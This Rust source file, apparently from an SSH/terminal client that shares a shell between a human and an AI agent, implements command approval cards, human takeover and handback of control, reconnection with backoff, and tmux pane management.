                    "approval_denied",
                    Some(&self.id),
                    Some(cmd),
                    serde_json::json!({}),
                    Some(&item.id),
                );
                Err(Error::ApprovalDenied {
                    reason: DeniedReason::Denied,
                })
            }
            DecisionMsg::Voided => {
                self.mark_status(&item.id, ApprovalStatus::Voided);
                return Err(Error::VoidedByHandback {
                    brief: self.gen_brief().await,
                });
            }
        }
    }

    fn mark_status(&self, id: &str, status: ApprovalStatus) {
        let mut items = self.center.items.lock().unwrap();
        if let Some(it) = items.get_mut(id) {
            it.status = status;
        }
        // 注意：这里**不动 decisions**。外部作废方（takeover/close_session）与本
        // future 的 select 多臂存在竞态——若在此摘除 oneshot 且不发送，rx 臂同时
        // 变 ready（Err(Canceled)），随机选中即把本应 VoidedByHandback 的路径污染
        // 成 Storage 错。oneshot 的清理归 wait_approval 自己的出口（forget_decision）
        // 与显式 send(Voided) 的收口方（close_session）。
    }

    /// 原子作废一张仍为 Pending 的审批卡，并持久化 + 推送 + 审计。
    ///
    /// 接管循环与 wait_approval 的代际轮询臂会并发收尾同一张卡；状态迁移必须在
    /// 同一把锁内完成且只允许一方拿到卡片，避免两边都以为对方会写审计而漏记。
    /// 返回 false 表示卡片已被别处收尾，调用方只需继续清理自己的 oneshot。
    fn void_pending_approval(&self, id: &str, reason: &str) -> bool {
        let voided = {
            let mut items = self.center.items.lock().unwrap();
            match items.get_mut(id) {
                Some(it) if it.status == ApprovalStatus::Pending => {
                    it.status = ApprovalStatus::Voided;
                    Some(it.clone())
                }
                _ => None,
            }
        };
        let Some(it) = voided else { return false };
        let _ = self.center.vault.save_approval(&it);
        let _ = self.center.audit.append(
            &Actor::Human,
            "approval_voided",
            Some(&self.id),
            Some(&it.command),
            serde_json::json!({"reason": reason, "agent": it.agent_id}),
            Some(id),
        );
        let _ = self.center.approvals_tx.send(ApprovalEvent::Updated(it));
        true
    }

    /// wait_approval 出口自清：摘除本卡仍挂着的 oneshot Sender（仅超时/取消/
    /// 接管返回等 waiter 自己退出时调用；无人再需要它，留着即泄漏）。
    fn forget_decision(&self, id: &str) {
        self.center.decisions.lock().unwrap().remove(id);
    }

    fn mark_edited(&self, id: &str, edited: &str) {
        let mut items = self.center.items.lock().unwrap();
        if let Some(it) = items.get_mut(id) {
            it.status = ApprovalStatus::ApprovedEdited;
            it.edited_command = Some(edited.to_string());
        }
    }

    /// 尽力停止：SIGINT→SIGQUIT 升级（Shell）；通道取消（Fresh）。逐条真实结果。
    /// pub(crate)：Agent「停止」按钮（SessionManager::cancel_agent_work）复用，
    /// 否则 Shell 命令只取消本地等待、远端进程照跑。
    pub(crate) async fn stop_one(
        &self,
        exec_id: &ExecId,
        running: &RunningExec,
    ) -> (ExecId, StopOutcome) {
        match running.mode {
            ExecMode::Shell => {
                let _ = self.channel.signal(TransportSignal::Interrupt).await;
                if self.wait_exec_exit(exec_id, Duration::from_secs(2)).await {
                    let code = self
                        .screen
                        .lock()
                        .await
                        .blocks
                        .last_blocks(1)
                        .last()
                        .and_then(|b| b.exit_code)
                        .unwrap_or(0);
                    return (exec_id.clone(), StopOutcome::Exited(code));
                }
                let _ = self.channel.signal(TransportSignal::Quit).await;
                if self.wait_exec_exit(exec_id, Duration::from_secs(2)).await {
                    return (exec_id.clone(), StopOutcome::Escalated);
                }
                (exec_id.clone(), StopOutcome::Unresponsive)
            }
            ExecMode::Fresh => {
                running.cancel.cancel();
                (exec_id.clone(), StopOutcome::Escalated)
            }
        }
    }

    async fn wait_exec_exit(&self, exec_id: &str, wait: Duration) -> bool {
        let deadline = Instant::now() + wait;
        loop {
            if !self.running.lock().unwrap().contains_key(exec_id) {
                return true; // 已从 running 移除 = 已退出
            }
            if Instant::now() >= deadline {
                return false;
            }
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
    }

    /// 接管契约（PRD FR-6 v0.5）。
    pub async fn takeover(self: &Arc<Self>, opts: ControlOpts) -> Result<TakeoverReport> {
        let mut owner = self.owner.lock().await;
        if *owner == ControlOwner::Human {
            drop(owner);
            // 幂等：重复接管直接返回当前状态
            return Ok(TakeoverReport {
                frozen: true,
                paused_queue: Vec::new(),
                stopped: Vec::new(),
                brief: *self.gen_brief().await,
            });
        }
        // 1) 冻结：控制权原子切换 + 代际 +1（所有交接前未开始请求作废）
        *owner = ControlOwner::Human;
        drop(owner);
        self.generation.fetch_add(1, Ordering::SeqCst);
        self.note_transition("人类接管（交接前未开始的请求全部作废）")
            .await;

        // 2) 作废待审批卡片（不可再生效）
        let voided_ids: Vec<ApprovalId> = {
            let items = self.center.items.lock().unwrap();
            items
                .iter()
                .filter(|(_, it)| it.session_id == self.id && it.status == ApprovalStatus::Pending)
                .map(|(id, _)| id.clone())
                .collect()
        };
        for id in &voided_ids {
            // 与 wait_approval 的代际轮询臂竞争同一张卡：由原子 helper 决定唯一
            // 收尾方，保证“接管作废”审计不因调度顺序丢失。
            let _ = self.void_pending_approval(id, "takeover");
        }

        // 3) 排队（未开始）exec 作废并列出
        let paused_queue: Vec<ExecId> = std::mem::take(&mut *self.pending.lock().unwrap());
        for id in &paused_queue {
            if let Some(c) = self.live_execs.lock().unwrap().get(id) {
                c.cancel();
            }
        }
        // 4) 排队传输作废
        {
            let mut transfers = self.transfers.lock().unwrap();
            for (_, t) in transfers.iter_mut() {
                t.cancel();
            }
        }
        // 5) send_keys 会话级授权失效（expires: 接管）
        self.send_keys_auth.lock().unwrap().clear();

        // 6) 尽力停止运行中任务（显式选项）
        let mut stopped = Vec::new();
        if opts.stop_running == StopPolicy::BestEffort {
            let running: Vec<(ExecId, RunningExec)> = self
                .running
                .lock()
                .unwrap()
                .iter()
                .map(|(k, v)| {
                    (
                        k.clone(),
                        RunningExec {
                            mode: v.mode,
                            cancel: v.cancel.clone(),
                            started: v.started,
                        },
                    )
                })
                .collect();
            for (id, r) in &running {
                let outcome = self.stop_one(id, r).await;
                stopped.push(outcome);
            }
        }

        let brief = self.gen_brief().await;
        let _ = self.center.audit.append(
            &Actor::Human,
            "takeover",
            Some(&self.id),
            None,
            serde_json::json!({"voided_approvals": voided_ids, "paused_queue": paused_queue, "stopped": stopped.iter().map(|(e, o)| (e, format!("{o:?}"))).collect::<Vec<_>>()}),
            None,
        );
        Ok(TakeoverReport {
            frozen: true,
            paused_queue,
            stopped,
            brief: *brief,
        })
    }

    /// 交还契约：恢复 Agent 控制权；旧请求不自动执行（已在接管时作废）。
    pub async fn handback(self: &Arc<Self>) -> Result<TakeoverReport> {
        {
            let mut owner = self.owner.lock().await;
            if *owner == ControlOwner::Agent {
                return Err(Error::InvalidInput("control already owned by agent".into()));
            }
            *owner = ControlOwner::Agent;
        }
        // R42（§6.7）：控制权一旦到过 Agent，此后 Human-owned 的入口措辞即「交还 Agent」。
        self.ever_agent_owned.store(true, Ordering::SeqCst);
        self.note_transition("人类交还（Agent 先读简报，再重新决定动作）")
            .await;
        let brief = self.gen_brief().await;
        let _ = self.center.audit.append(
            &Actor::Human,
            "handback",
            Some(&self.id),
            None,
            serde_json::json!({}),
            None,
        );
        Ok(TakeoverReport {
            frozen: false,
            paused_queue: Vec::new(),
            stopped: Vec::new(),
            brief: *brief,
        })
    }

    /// 断线 → 尽力重连（不含注入；注入由 pump 在"先订阅"之后调用 reinject_integration）。
    /// R26（§6.4）：全程发射 session-state 事件（Degraded → Reconnecting{attempt≤max}
    /// → Reconfirming | Disconnected）；retry_stop 置位后下一检查点（≤250ms）停止重试。
    /// R04：次数与退避阶梯取自 `reconnect_plan`（默认 5 次 / 1-2-4-8s + 抖动）；
    /// 认证失败/指纹拒绝是定论，不占后续重试次数；会话被关闭（Closed）时立即退场，
    /// 不再把 Closed 改写成 Reconnecting/Disconnected。
    pub async fn on_transport_reconnect(self: &Arc<Self>) {
        {
            let mut st = self.state.lock().await;
            if *st == SessionState::Closed {
                return;
            }
            *st = SessionState::Degraded;
        }
        self.retry_stop.store(false, Ordering::SeqCst);
        self.note_transition("连接退化，尝试重连").await;
        self.emit_state(SessionState::Degraded, None, None, None)
            .await;
        let plan = self.reconnect_plan.lock().unwrap().clone();
        let max = plan.max_attempts.max(1);
        for attempt in 1..=max {
            if self.retry_stop.load(Ordering::SeqCst) {
                let mut st = self.state.lock().await;
                if *st == SessionState::Closed {
                    return;
                }
                *st = SessionState::Disconnected;
                drop(st);
                self.note_transition("用户停止自动重连（Disconnected）")
                    .await;
                self.emit_state(
                    SessionState::Disconnected,
                    None,
                    None,
                    Some("已停止自动重连".into()),
                )
                .await;
                return;
            }
            {
                let mut st = self.state.lock().await;
                if *st == SessionState::Closed {
                    return;
                }
                *st = SessionState::Reconnecting;
            }
            self.emit_state(SessionState::Reconnecting, Some(attempt), Some(max), None)
                .await;
            match self.channel.reconnect().await {
                Ok(()) => {
                    if *self.state.lock().await == SessionState::Closed {
                        return;
                    }
                    // 重连成功 ≠ 现场延续：cwd/env 事实降级；新 shell 需重新注入集成
                    // （tmux 面板重建挂在 reinject_integration 尾：此刻状态仍是
                    // Reconnecting，状态门会拒）
                    self.reset_scene_after_reconnect().await;
                    return;
                }
                Err(e) => {
                    tracing::warn!(session = %self.id, attempt, "reconnect failed: {e}");
                    // 认证失败/指纹拒绝是定论：继续打满 5 次只会在 fail2ban 类策略下
                    // 雪上加霜，也与 FAQ「不可重试错误不会自动绕过」不符。
                    if matches!(e, Error::AuthFailed | Error::HostKeyRejected(_)) {
                        let mut st = self.state.lock().await;
                        if *st == SessionState::Closed {
                            return;
                        }
                        *st = SessionState::Disconnected;
                        drop(st);
                        self.note_transition("重连失败（认证/指纹，不可重试）")
                            .await;
                        self.emit_state(
                            SessionState::Disconnected,
                            None,
                            None,
                            Some(format!("重连失败（不可重试）：{e}")),
                        )
                        .await;
                        return;
                    }
                    if attempt == max {
                        break;
                    }
                    // 分片睡眠：停止重试的等待延迟 ≤250ms（整段退避 sleep 会吞停止请求）
                    let mut left = Duration::from_millis(jitter_ms(plan.delay_ms(attempt)));
                    while !left.is_zero() {
                        if self.retry_stop.load(Ordering::SeqCst) {
                            break;
                        }
                        let step = left.min(Duration::from_millis(250));
                        tokio::time::sleep(step).await;
                        left -= step;
                    }
                }
            }
        }
        // 最后一次尝试期间按下的停止也要如实记账，不冒充「全部失败」
        if self.retry_stop.load(Ordering::SeqCst) {
            let mut st = self.state.lock().await;
            if *st == SessionState::Closed {
                return;
            }
            *st = SessionState::Disconnected;
            drop(st);
            self.note_transition("用户停止自动重连（Disconnected）")
                .await;
            self.emit_state(
                SessionState::Disconnected,
                None,
                None,
                Some("已停止自动重连".into()),
            )
            .await;
            return;
        }
        let mut st = self.state.lock().await;
        if *st == SessionState::Closed {
            return;
        }
        *st = SessionState::Disconnected;
        drop(st);
        self.note_transition("重连失败（Disconnected）").await;
        self.emit_state(
            SessionState::Disconnected,
            None,
            None,
            Some(format!("自动重连 {max} 次均失败")),
        )
        .await;
    }

    /// R26：会话状态事件广播（尽力发送；无订阅者时静默——UI 兜底 3s 列表轮询）。
    pub async fn emit_state(
        &self,
        state: SessionState,
        attempt: Option<u32>,
        max_attempts: Option<u32>,
        detail: Option<String>,
    ) {
        let _ = self.center.state_tx.send(SessionStateEvent {
            session_id: self.id.clone(),
            state,
            attempt,
            max_attempts,
            detail,
        });
    }

    /// 终端里的「提交命令」键：Enter（CR/LF）或粘贴文本中的换行。
    /// 方向键、鼠标报告、单个可打印字符都只说明连接活着，不算命令已提交。
    pub(crate) fn is_command_submit(keys: &str) -> bool {
        keys.contains(['\r', '\n'])
    }

    /// tmux 墙视图把 Enter 作为键名传给 `send-keys`，不经过原始字节路径。
    /// C-j 在 readline 里同样是 accept-line，一并算提交。
    pub(crate) fn is_tmux_submit(keys: &[String]) -> bool {
        keys.iter()
            .any(|k| matches!(k.as_str(), "Enter" | "C-m" | "C-j" | "KPEnter"))
    }

    /// 退出 Reconfirming 的唯一收口：人类已在新连接上提交命令（exec 成功或终端
    /// 回车）即证明现场可用。状态、计数、留痕、事件一起推进；重复调用幂等。
    pub(crate) async fn complete_reconfirm(&self) {
        {
            let mut st = self.state.lock().await;
            if *st != SessionState::Reconfirming {
                return;
            }
            *st = SessionState::Connected;
        }
        self.verification_hits.fetch_add(1, Ordering::SeqCst);
        self.note_transition("重确认完成：核实事实恢复 Confirmed")
            .await;
        self.emit_state(SessionState::Connected, None, None, None)
            .await;
    }

    /// 重连成功后的现场重置：残留 open block 强制收尾（旧 shell 已死，永不闭合——
    /// 不收尾则后续 shell exec 全部等块空闲超时）；集成标记计数重置（旧连接的
    /// saw_133 粘滞会让重注入就绪等待立即放行、run_shell 误判可用，§6-17）；
    /// cwd 事实降级（新 shell 不延续现场）。
    pub async fn reset_scene_after_reconnect(&self) {
        let mut s = self.screen.lock().await;
        s.reset_integration_tracking();
        // Screen 层收尾：强制闭合打开块 + 落账未回填的块输出采集窗（尾窗滞留的
        // 输出不随窗作废）
        s.force_close_open(chrono::Utc::now());
        s.invalidate_cwd();
    }

    // ---- tmux 面板：开格 / 重建 ----

    /// 远端 tmux 会话解析（`ls -F '#{session_id}|#{session_name}'`；独立通道 8s 窗）。
    /// 三态：Some(Some((id, name)))=存在并带回**当下**的 id 与名字（探测数据过期期间
    /// 被改名也以此为准）；Some(None)=**确认**不存在（命令跑完且非零退出）；None=无法
    /// 判定（通道失败/超时——掉线途中常见，绝不能当「不存在」摘清单；126/127 是
    /// shell 找不到或跑不了 tmux 本身，同样说明不了会话在不在）。id 形状不合（极老
    /// tmux 的空段）返回空串，开格退化按名。
    pub(crate) async fn tmux_session_resolve(
        &self,
        sel: &str,
    ) -> Option<Option<(String, String, u32)>> {
        // display-message -p -t '<sel>:':带目标取格式值（list-sessions **没有 -t**——真机
        // exec 通道 stderr 实证 "command list-sessions: unknown flag -t"；交互壳里
        // RC=0 的"验证"是回显行被当输出的假证据）。尾冒号=会话当前窗格（坑 81 同因）。
        let has = format!(
            "tmux display-message -p -t {} '#{{session_id}}|#{{pid}}|#{{session_name}}'",
            crate::SessionManager::tmux_sq(&format!("{sel}:"))
        );
        let cancel = session_api::transport::tokio_util_sync::CancellationToken::new();
        let opts = session_api::ExecOpts {
            mode: session_api::ExecMode::Fresh,
            timeout: Some(std::time::Duration::from_secs(8)),
            output_cap: Some(4096),
            env: Default::default(),
        };
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(8);
        match self
            .channel
            .exec_fresh(&has, &opts, deadline, &cancel)
            .await
        {
            Ok(out) if out.completed => match out.exit_code {
                Some(0) => {
                    // 只取首行；id 形状闸与探针同口径（`$数值`，否则留空）
                    let text = String::from_utf8_lossy(&out.stdout);
                    let line = text
                        .lines()
                        .find(|l| !l.trim().is_empty())
                        .unwrap_or("")
                        .trim_end_matches('\r');
                    // id|pid|名：名放最后（会话名可含 `|`，从左切两刀即可完整保留）
                    let mut parts = line.splitn(3, '|');
                    let (id, pid, name) = match (parts.next(), parts.next(), parts.next()) {
                        (Some(i), Some(pp), Some(nm)) => (i.trim(), pp.trim(), nm.trim()),
                        _ => ("", "", line.trim()),
                    };
                    let server_pid = pid.parse::<u32>().unwrap_or(0);
                    let id = id
                        .strip_prefix('$')
                        .filter(|rest| !rest.is_empty() && rest.bytes().all(|b| b.is_ascii_digit()))
                        .map(|rest| format!("${rest}"))
                        .unwrap_or_default();
                    if name.is_empty() {
                        Some(None)
                    } else {
                        Some(Some((id, name.to_string(), server_pid)))
                    }
                }
                Some(126) | Some(127) => None,
                _ => Some(None),
            },
            _ => None,
        }
    }

    /// 打开一条面板通道（GUI tmux_pane_open 与重连重建共用）。防呆与核验在此：
    /// 会话名形状闸、状态门、与主视图同会话拒绝、同名去重与格数上限（仅新开）、
    /// 远端 has-session 核验（防探测数据过期后开空格）。命令即通道引导期启动项
    /// （request_pty + request_exec）——前台尚无交互程序，坑 84 的注入难题天然
    /// 不沾；`-u` 强制 UTF-8：exec 通道是非交互 shell，LANG 可能缺失，tmux 会把
    /// 宽字符画成 `_`（claude code 满屏 Unicode）。rebuild=true 时原位换装：
    /// 不查重、不入清单、替换同名死条目。
    pub(crate) async fn pane_open_inner(
        self: &Arc<Self>,
        name: &str,
        cols: u16,
        rows: u16,
        rebuild: bool,
    ) -> std::result::Result<u32, PaneOpenError> {
        // 闸只拒控制字符（命令构造侧 tmux_sq 全覆盖后，引号/反斜杠是合法 tmux
        // 名——远端改名跟随会把这类名字写进愿望清单，闸过严=重建时把用户的格子
        // 无声拆掉。审查轮 P2：闸与构造面语义对齐）
        if name.is_empty() || name.chars().any(|c| c.is_control()) {
            return Err(PaneOpenError::Fatal(Error::InvalidInput(
                "非法的 tmux 会话名".into(),
            )));
        }
        {
            let st = *self.state.lock().await;
            let ok = if rebuild {
                !matches!(st, SessionState::Disconnected | SessionState::Closed)
            } else {
                matches!(st, SessionState::Connected | SessionState::Reconfirming)
            };
            if !ok {
                return Err(PaneOpenError::Transient(Error::InvalidInput(
                    "会话未连接，无法打开面板窗格".into(),
                )));
            }
        }
        // 在途预占也算占着：主视图即将展示的会话不同时开进面板
        if self
            .tmux_view
            .lock()
            .unwrap()
            .holds(&crate::tmux_view::TmuxBinding::named(name))
        {
            return Err(PaneOpenError::Fatal(Error::ViewConflict(format!(
                "会话 {name} 已在主视图（tmux attach）——同一会话不做两路视图"
            ))));
        }
        if !rebuild {
            let dup = self.pane_wishlist.lock().unwrap().iter().any(|n| n == name);
            if dup {
                return Err(PaneOpenError::Fatal(Error::InvalidInput(format!(
                    "面板已包含会话 {name}"
                ))));
            }
            if self.pane_wishlist.lock().unwrap().len() >= PANE_MAX {
                return Err(PaneOpenError::Fatal(Error::InvalidInput(format!(
                    "面板最多 {PANE_MAX} 个窗格"
                ))));
            }
        }
        let ver = self.tmux.lock().unwrap().version.clone();
        let sel = crate::SessionManager::tmux_selector(ver.as_deref(), name);
        // 解析出**当下**的 id+名字再开：rebuild 先按清单死条目记下的 id 试（掉线期间
        // 远端改了名也能原位跟上——id 不换、名字换）；id 确认失效（tmux 服务器重启
        // 重排 id）或判定不了回落按名。新开恒按名解析。名字以解析结果为准（探测
        // 数据过期期间被改名也以此开）。
        let (dead_sid, dead_pid) = if rebuild {
            self.panes
                .lock()
                .unwrap()
                .values()
                .find(|p| p.is_named(name) && p.dead.load(Ordering::SeqCst))
                .map(|p| (p.tmux_sid.clone(), p.born_server_pid))
                .unwrap_or_default()
        } else {
            (String::new(), 0)
        };
        let resolved = if dead_sid.is_empty() {
            self.tmux_session_resolve(&sel).await
        } else {
            match self.tmux_session_resolve(&dead_sid).await {
                // 纪元闸：tmux 服务器在格子死亡期间重启过，旧 id 会**成功**解析成新纪元
                // 的别的会话——pid 对不上即视为 id 失效，回落按名（两侧任一未知不拦）
                Some(Some(r)) if dead_pid == 0 || r.2 == 0 || r.2 == dead_pid => Some(Some(r)),
                _ => self.tmux_session_resolve(&sel).await,
            }
        };
        let (tmux_sid, cur_name, cur_pid) = match resolved {
            Some(Some((id, nm, pid))) => (id, nm, pid),
            Some(None) => {
                return Err(PaneOpenError::Gone(Error::InvalidInput(format!(
                    "tmux 会话不存在：{name}"
                ))))
            }
            None => {
                return Err(PaneOpenError::Transient(Error::InvalidInput(
                    "无法确认 tmux 会话（连接不稳）".into(),
                )))
            }
        };
        // id 在手就用 id attach：改名与开格竞态也不开错对象
        let sel_open = if tmux_sid.is_empty() {
            sel
        } else {
            tmux_sid.clone()
        };
        let cmd = format!(
            "tmux -u attach -t {}",
            crate::SessionManager::tmux_sq(&sel_open)
        );
        let (cols, rows) = (cols.max(2), rows.max(2));
        let ich = self
            .channel
            .open_interactive_channel(&cmd, cols, rows)
            .await
            .map_err(PaneOpenError::Transient)?;
        let pane_id = self.pane_seq.fetch_add(1, Ordering::SeqCst) + 1;
        let rx = ich.subscribe_output();
        let pane = Arc::new(TmuxPane {
            id: pane_id,
            tmux_session: StdMutex::new(cur_name.clone()),
            tmux_sid: tmux_sid.clone(),
            born_server_pid: cur_pid,
            ch: ich,
            mux: StdMutex::new(PaneMux::default()),
            dead: AtomicBool::new(false),
            size: StdMutex::new((cols, rows)),
            born: std::time::Instant::now(),
        });
        // 两次 await（解析、开通道）期间可能有人关格、关会话、并发开格或主视图
        // attach 了同会话：核验与登记在同一临界区重做（锁序：panes → wishlist →
        // tmux_view，tmux_attach 的「核验+预占」段同序），不过即关掉刚开的通道——
        // 否则会突破去重/上限/两路视图防呆，或留下清单外、界面看不见的孤儿通道。
        // 同会话判定按 id 优先（id 缺失退化按名）。
        let reject = {
            let mut panes = self.panes.lock().unwrap();
            let mut wish = self.pane_wishlist.lock().unwrap();
            let listed = wish.iter().any(|n| n == name);
            let attached_conflict =
                self.tmux_view
                    .lock()
                    .unwrap()
                    .holds(&crate::tmux_view::TmuxBinding {
                        name: cur_name.clone(),
                        id: tmux_sid.clone(),
                        server_pid: 0,
                    });
            if attached_conflict {
                Some(PaneOpenError::Fatal(Error::ViewConflict(format!(
                    "会话 {cur_name} 已在主视图（tmux attach）——同一会话不做两路视图"
                ))))
            } else if rebuild {
                let live = panes.values().any(|p| {
                    !p.dead.load(Ordering::SeqCst)
                        && ((p.tmux_sid == tmux_sid && !tmux_sid.is_empty())
                            || p.is_named(&cur_name))
                });
                if !listed || live {
                    Some(PaneOpenError::Transient(Error::InvalidInput(format!(
                        "面板已变更，放弃重建 {name}"
                    ))))
                } else {
                    // 掉线期间远端改名（探针没跑过、清单还是旧名）：清单随解析结果
                    // 原位换名，保序不变
                    if cur_name != name {
                        if let Some(w) = wish.iter_mut().find(|n| n.as_str() == name) {
                            *w = cur_name.clone();
                        }
                    }
                    // 原位换装：同 id/同名的死条目让位（前端按新 pane_id 换 xterm，旧格 dispose）
                    panes.retain(|_, p| {
                        !(p.tmux_sid == tmux_sid && !tmux_sid.is_empty()) && !p.is_named(&cur_name)
                    });
                    panes.insert(pane_id, pane.clone());
                    None
                }
            } else if listed
                || (!tmux_sid.is_empty()
                    && panes
                        .values()
                        .any(|p| p.tmux_sid == tmux_sid && !p.dead.load(Ordering::SeqCst)))
            {
                Some(PaneOpenError::Fatal(Error::InvalidInput(format!(
                    "面板已包含会话 {cur_name}"
                ))))
            } else if wish.len() >= PANE_MAX {
                Some(PaneOpenError::Fatal(Error::InvalidInput(format!(
                    "面板最多 {PANE_MAX} 个窗格"
                ))))
            } else {
                panes.insert(pane_id, pane.clone());
                wish.push(cur_name.clone());
                None
            }
        };
        if let Some(e) = reject {
            let _ = pane.ch.close().await;
            return Err(e);
        }
        // close_session 先置 Closed 再收格：登记若落在收格之后，此处必见 Closed——撤回
        if *self.state.lock().await == SessionState::Closed {
            self.panes.lock().unwrap().remove(&pane_id);
            self.pane_wishlist.lock().unwrap().clear();
            let _ = pane.ch.close().await;
            return Err(PaneOpenError::Fatal(Error::SessionClosed));
        }
        crate::spawn_pane_pump(self.clone(), pane, rx);
        let _ = self.center.audit.append(
            &Actor::Human,
            "tmux_pane_open",
            Some(&self.id),
            Some(&cmd),
            serde_json::json!({"tmux_session": cur_name, "pane_id": pane_id, "rebuild": rebuild}),
            None,
        );
        Ok(pane_id)
    }

    /// tmux 面板重建：按愿望清单为「缺活通道」的名字原位重开。触发点=重注入
    /// 尾（自动/手动重连两路都经过）与单格掉线（连接仍健康）。串行锁内重读
    /// 现状，并发触发不双开。确认会话消失（Gone）或与主视图撞会话（Fatal）→
    /// 摘清单与死条目；瞬时失败（探测超时/通道开不出）保留并**退避重试**——
    /// 格子不能干等下一次断线才有触发源；会话掉线/关闭则立即停手。
    pub fn spawn_pane_rebuild(self: &Arc<Self>) {
        self.spawn_pane_rebuild_after(0);
    }

    /// attempt>0 为退避重试：先睡再取串行锁（锁内不睡——一个名字反复失败不该
    /// 堵住其余名字，也不该挡住下一次重连触发的重建）。
    fn spawn_pane_rebuild_after(self: &Arc<Self>, attempt: u32) {
        if self.kind != "ssh" {
            return;
        }
        let this = self.clone();
        tokio::spawn(async move {
            if attempt > 0 {
                tokio::time::sleep(PANE_REBUILD_BACKOFF * (1u32 << (attempt - 1))).await;
            }
            let mut deferred = false;
            {
                let _serial = this.pane_rebuild_lock.lock().await;
                // 掉线/关闭期间不动：重连成功后 reinject 尾会重新触发
                let st = *this.state.lock().await;
                if matches!(st, SessionState::Disconnected | SessionState::Closed) {
                    return;
                }
                let names = this.pane_wishlist.lock().unwrap().clone();
                for name in names {
                    // 关格/清场可能在锁等待期间发生：每项重查仍在清单里
                    if !this
                        .pane_wishlist
                        .lock()
                        .unwrap()
                        .iter()
                        .any(|n| n == &name)
                    {
                        continue;
                    }
                    let (has_alive, size) = {
                        let panes = this.panes.lock().unwrap();
                        let alive = panes
                            .values()
                            .any(|p| p.is_named(&name) && !p.dead.load(Ordering::SeqCst));
                        let size = panes
                            .values()
                            .find(|p| p.is_named(&name))
                            .map(|p| *p.size.lock().unwrap())
                            .unwrap_or((120, 32));
                        (alive, size)
                    };
                    if has_alive {
                        continue;
                    }
                    match this.pane_open_inner(&name, size.0, size.1, true).await {
                        Ok(_) => {}
                        Err(PaneOpenError::Transient(e)) => {
                            tracing::warn!(session = %this.id, tmux = %name, attempt, "pane rebuild deferred: {e}");
                            deferred = true;
                        }
                        Err(PaneOpenError::Gone(e)) | Err(PaneOpenError::Fatal(e)) => {
                            tracing::info!(session = %this.id, tmux = %name, "pane dropped: {e}");
                            this.pane_drop_name(&name);
                        }
                    }
                }
            }
            if deferred && attempt < PANE_REBUILD_RETRIES {
                let st = *this.state.lock().await;
                if matches!(st, SessionState::Connected | SessionState::Reconfirming) {
                    this.spawn_pane_rebuild_after(attempt + 1);
                }
            }
        });
    }

    /// 摘除某 tmux 会话名的面板（清单 + 表内同名条目；不关通道——调用方按需）。
    pub(crate) fn pane_drop_name(&self, name: &str) {
        self.pane_wishlist.lock().unwrap().retain(|n| n != name);
        self.panes.lock().unwrap().retain(|_, p| !p.is_named(name));
    }

    /// C3（R24）三注入点收敛：按 host_setting 注入集成片段。返回是否注入
    /// （host_setting=false → Disabled 不注入不等 OSC——DC3/P3；B12 重连同口径）。
    /// V2：注入文本前置探针行（同批执行在钩子安装前，不产生命令块），并派
    /// 旁路判型任务——fish 登录主机补写 fish 片段（bash/zsh/sh 族零额外动作）。
    pub async fn inject_integration(self: &Arc<Self>) -> bool {
        if self.host.shell_integration != Some(true) || self.kind != "ssh" {
            *self.integration.lock().unwrap() = session_api::IntegrationState::Disabled;
            return false;
        }
        // 重连重探：复位上一轮的阻断判定（远端默认 shell 可能已更换）
        self.remote_shell_blocked.store(false, Ordering::Relaxed);
        // 先订阅再写：探针输出不得落入无订阅者窗口（与泵同款纪律）
        let probe_rx = self.channel.subscribe_output();
        let snippet = format!(
            "{}\n{}\n",
            crate::SSH_SHELL_PROBE,
            crate::ssh_integration_snippet()
        );
        let mut text = snippet;
        text.push('\n');
        {
            let mut s = self.screen.lock().await;
            s.register_outgoing(text.as_bytes(), term_core::BlockSource::Human);
        }
        let _ = self
            .channel
            .write(&crate::charset::encode(self.host.charset, &text))
            .await;
        *self.integration.lock().unwrap() = session_api::IntegrationState::Pending;
        self.spawn_shell_family_probe(probe_rx);
        true
    }

    /// V2 旁路判型：监听注入批次输出，探针标记判出 Fish 才补写 fish 片段。
    /// 判型失败/超时/sh 族 → 静默退出（sh 片段已就位，行为与 V1 完全一致）。
    /// 用户刚敲过键（<2s）则放弃补写：避免补写文本插进用户正在输入的命令行。
    ///
    /// 探针行同时带回主 PTY 的 tty——tmux 视图模型的客户端身份（`tmux_view.rs`），
    /// 在这里落账。判出家族即停等（Fish 补写不等超时）；家族是 sh 但 tty 已到手
    /// 也停等；tty 段只到了一半（回包拆在包边界）则等到行结束再取。
    fn spawn_shell_family_probe(self: &Arc<Self>, mut rx: broadcast::Receiver<Vec<u8>>) {
        let h = self.clone();
        let jh = tokio::spawn(async move {
            let mut buf: Vec<u8> = Vec::new();
            // 窗口 10s 与重连路径同源：冷容器/高负载下首个提示符实测 3s 不够，
            // 3s 时慢登录 fish 主机判型永远落空、且此后每次 run_shell 罚等 10s
            // （找茬轮 F3 对齐重连注释的实测数据）。
            let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
            let mut windows_blocked = false;
            loop {
                tokio::select! {
                    chunk = rx.recv() => match chunk {
                        Ok(b) => {
                            buf.extend_from_slice(&b);
                            if buf.len() > 64 * 1024 {
                                buf.drain(..buf.len() - 64 * 1024);
                            }
                            let text = String::from_utf8_lossy(&buf);
                            if crate::windows_probe_error(&text) {
                                windows_blocked = true;
                                break;
                            }
                            if let Some(p) = crate::parse_shell_probe(&text) {
                                let family_settled =
                                    p.family != crate::RemoteShellFamily::Sh && !p.tty_pending;
                                if p.tty.is_some() || family_settled {
                                    break;
                                }
                            }
                        }
                        Err(broadcast::error::RecvError::Lagged(_)) => continue,
                        Err(_) => return, // 通道关闭：会话退场，不补写
                    },
                    _ = tokio::time::sleep_until(deadline) => break,
                }
            }
            let probe = crate::parse_shell_probe(&String::from_utf8_lossy(&buf));
            if windows_blocked {
                // 找茬轮 F1：cmd/PowerShell 没有 printf，注入批次（探针行+片段+
                // 尾清屏）只会逐行报错且永不清除。发 cls 自愈清屏并置阻断旗标，
                // run_shell 从此立即如实拒绝（host_setting 如实为 true：是平台
                // 没有可注入的 POSIX shell，不是用户没开开关）。
                h.mark_remote_shell_blocked().await;
                return;
            }
            let (family, tty) = probe
                .as_ref()
                .map(|p| (Some(p.family), p.tty.clone()))
                .unwrap_or((None, None));
            if let Some(tty) = tty {
                h.tmux_view.lock().unwrap().tty = Some(tty);
            }
            if family != Some(crate::RemoteShellFamily::Fish) {
                return;
            }
            // 刚敲过键不放补写文本（防插队进用户命令行）；本次放弃，重连重探。
            if let Some(t) = *h.last_human_input.lock().await {
                if t.elapsed() < Duration::from_secs(2) {
                    return;
                }
            }
